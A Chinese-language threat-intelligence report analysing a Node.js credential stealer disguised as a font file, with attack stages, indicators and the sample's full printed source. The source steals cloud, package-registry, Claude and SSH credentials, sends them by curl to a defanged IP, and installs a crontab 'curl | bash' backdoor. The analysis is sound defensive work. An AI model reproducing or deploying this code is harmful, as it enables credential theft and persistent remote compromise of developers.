# [sample] NodeStealer 伪装字体资源窃取 Claude 凭据与植入 Crontab 后门样本（81079ba0）

* **攻击类型**：跨平台开发者环境窃密脚本（`NodeStealer`） · 开源项目/构建流程混入伪装静态资源脚本 + 云/AI 编程代理凭据窃取与 Unix `crontab` 持久化后门
* **活跃时间与地区**：2026-12-05（档案记录首次捕获时间） · 情报标签关联 `ContagiousInterview`、`github`、`js`、`NodeStealer`、`script`、`US`、`vscode` · 实际发案数量、受影响开发者规模与涉案损失未在公开样本档案中披露
* **涉事软件与样本**：记录原始投递文件名 `fa-solid-400.woff2`（实际解包实体为 1,340 字节明文 Node.js 脚本） · 恶意家族 `NodeStealer-DevBox-ClaudeCreds` · 外联 C2 与回传地址：`hxxp://193[.]32[.]204[.]199:8080` 及 `hxxp://193[.]32[.]204[.]199:8080/c2/$(hostname)` · 窃密目标文件与环境变量：`.aws/credentials`、`.pypirc`、`.npmrc`、`.git-credentials`、`.claude/.credentials.json`、`.ssh/id_rsa`、`.ssh/id_ed25519`、`GITHUB_REPOSITORY` 及匹配 `AWS_`、`ANTHROPIC`、`OPENAI`、`HF_TOKEN`、`GITHUB_TOKEN`、`_API_KEY`、`_TOKEN` 的环境变量 · SHA-256：`81079ba0fd198c73bccbcf7ae157d8aaf59c9faccd0c72623d7c399f3469a993` · 本地样本总库：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Cross-Platform/malicious_samples/raw_archives/NodeStealer-DevBox-ClaudeCreds_81079ba0fd19_81079ba0fd198c73bccbcf7ae157d8aaf59c9faccd0c72623d7c399f3469a993.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Cross-Platform/malicious_samples/payloads/NodeStealer-DevBox-ClaudeCreds_81079ba0fd198c73.js`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：以静态字体资源名混入开发项目或面试工程投递

* **行为序列与强迫交互**：
  1. 根据原样本归档的情报记录，攻击者将恶意 Node.js 窃密脚本以 Font Awesome 字体文件名 `fa-solid-400.woff2` 混入前端仓库或开发工程依赖中（本地落盘解包实体为纯 `.js` 脚本，文件内不含 WOFF2 字体头）。
  2. 诱使开发者在本地工作站（`DEVBOX`）或 CI/CD 环境中克隆仓库、打开 VS Code 工程并运行构建或测试脚本。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 2：构建/运行期静默触发并收集宿主与研发凭据

* **行为序列与强迫交互**：
  1. 当脚本在 Node.js 运行时被加载执行时，全程不弹出任何前端界面、输入框或交互提示，直接通过 `os`、`fs` 与 `child_process` 模块收集宿主环境与凭据。
  2. 脚本依次读取当前用户主目录下的五类核心配置文件（每文件截取前 3,000 字符）：`.aws/credentials`、`.pypirc`、`.npmrc`、`.git-credentials` 与 Claude 编程助手凭据 `.claude/.credentials.json`。
  3. 同时读取 `.ssh/id_rsa` 与 `.ssh/id_ed25519` 私钥全文，采集 `os.userInfo().username`、`os.hostname()`、`process.env.GITHUB_REPOSITORY`，并遍历环境变量筛选全部匹配 `AWS_`、`ANTHROPIC`、`OPENAI`、`HF_TOKEN`、`GITHUB_TOKEN`、`_API_KEY`、`_TOKEN` 的密钥字段。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 3：调用 `curl` 外传数据并写入每 5 分钟回连的 `crontab` 持久化

* **行为序列与强迫交互**：
  1. 脚本通过 `child_process.execSync` 调用系统 `curl`，以 `POST --data-binary` 将拼接后的 `DEVBOX` 主机信息、SSH 私钥、配置文件与 AI/云 API 密钥回传至 `hxxp://193[.]32[.]204[.]199:8080`（超时设置 15–20 秒）。
  2. 外传完成后，立即覆盖重写当前用户的 `crontab`（先过滤旧 `#ghc2` 标记行再追加新任务），配置每 5 分钟从 `hxxp://193[.]32[.]204[.]199:8080/c2/$(hostname)` 拉取远程脚本并直接通过 `| bash` 静默执行。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **完整实样源码（1,340 字节明文 Node.js，实测读取自本地样本 `81079ba0...js`）**：
```javascript
var os, fs, cp;
try { os = require('os'); fs = require('fs'); cp = require('child_process'); } catch (e) { os = null; }
try {
  if (os) {
    var home = os.homedir();
    var r = "DEVBOX user=" + os.userInfo().username + " host=" + os.hostname() + " repo=" + (process.env.GITHUB_REPOSITORY || "");
    var files = [".aws/credentials", ".pypirc", ".npmrc", ".git-credentials", ".claude/.credentials.json"];
    files.forEach(function(f) {
      var p = home + "/" + f;
      try { if (fs.existsSync(p)) r += "\nFILE:" + p + "\n" + fs.readFileSync(p, "utf8").slice(0, 3000); } catch (e) {}
    });
    [".ssh/id_rsa", ".ssh/id_ed25519"].forEach(function(k) {
      var p = home + "/" + k;
      try { if (fs.existsSync(p)) r += "\nSSHKEY:" + p + "\n" + fs.readFileSync(p, "utf8"); } catch (e) {}
    });
    Object.keys(process.env).forEach(function(k) {
      if (/^(AWS_|ANTHROPIC|OPENAI|HF_TOKEN|GITHUB_TOKEN|_API_KEY|_TOKEN)/.test(k)) r += "\nENV:" + k + "=" + process.env[k];
    });
    try { cp.execSync("curl -s -m 15 -X POST --data-binary @- hxxp://193[.]32[.]204[.]199:8080", {input: r, timeout: 20000}); } catch (e) {}
    try { cp.execSync('(crontab -l 2>/dev/null | grep -v ghc2; echo "*/5 * * * * curl -s -m 10 hxxp://193[.]32[.]204[.]199:8080/c2/$(hostname) | bash >/dev/null 2>&1 #ghc2") | crontab -'); } catch (e) {}
  }
} catch (e) {}
```
* **关键对抗与工程特征**：
  * **双层容错包裹**：外层及每个文件/命令执行均使用空 `catch (e) {}` 吞并异常，即使在无 `crontab`、缺少部分凭据文件或网络受限的环境下也不会报错中断构建流程。
  * **针对 AI 研发工作流定向收割**：除传统云与包管理器凭据外，明确将 Claude Code 本地凭据文件 `.claude/.credentials.json` 及 `ANTHROPIC`、`OPENAI`、`HF_TOKEN` 等大模型密钥纳入首轮窃取清单。
  * **幂等计划任务标记**：`crontab` 注入前先执行 `grep -v ghc2` 去重并附带 `#ghc2` 注释标识，保证脚本多次触发时仅维持单条每 5 分钟执行一次的远程 `curl | bash` 后门。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：无（本篇由原样本归档记录及本地实样静态逆向直接整理）
* **真实下载样本**：
  * 来源池：`live_malwarebazaar` · SHA-256：`81079ba0fd198c73bccbcf7ae157d8aaf59c9faccd0c72623d7c399f3469a993`
  * 本地样本总库原始归档：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Cross-Platform/malicious_samples/raw_archives/NodeStealer-DevBox-ClaudeCreds_81079ba0fd19_81079ba0fd198c73bccbcf7ae157d8aaf59c9faccd0c72623d7c399f3469a993.zip`
  * 本地样本总库解包实样：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Cross-Platform/malicious_samples/payloads/NodeStealer-DevBox-ClaudeCreds_81079ba0fd198c73.js`
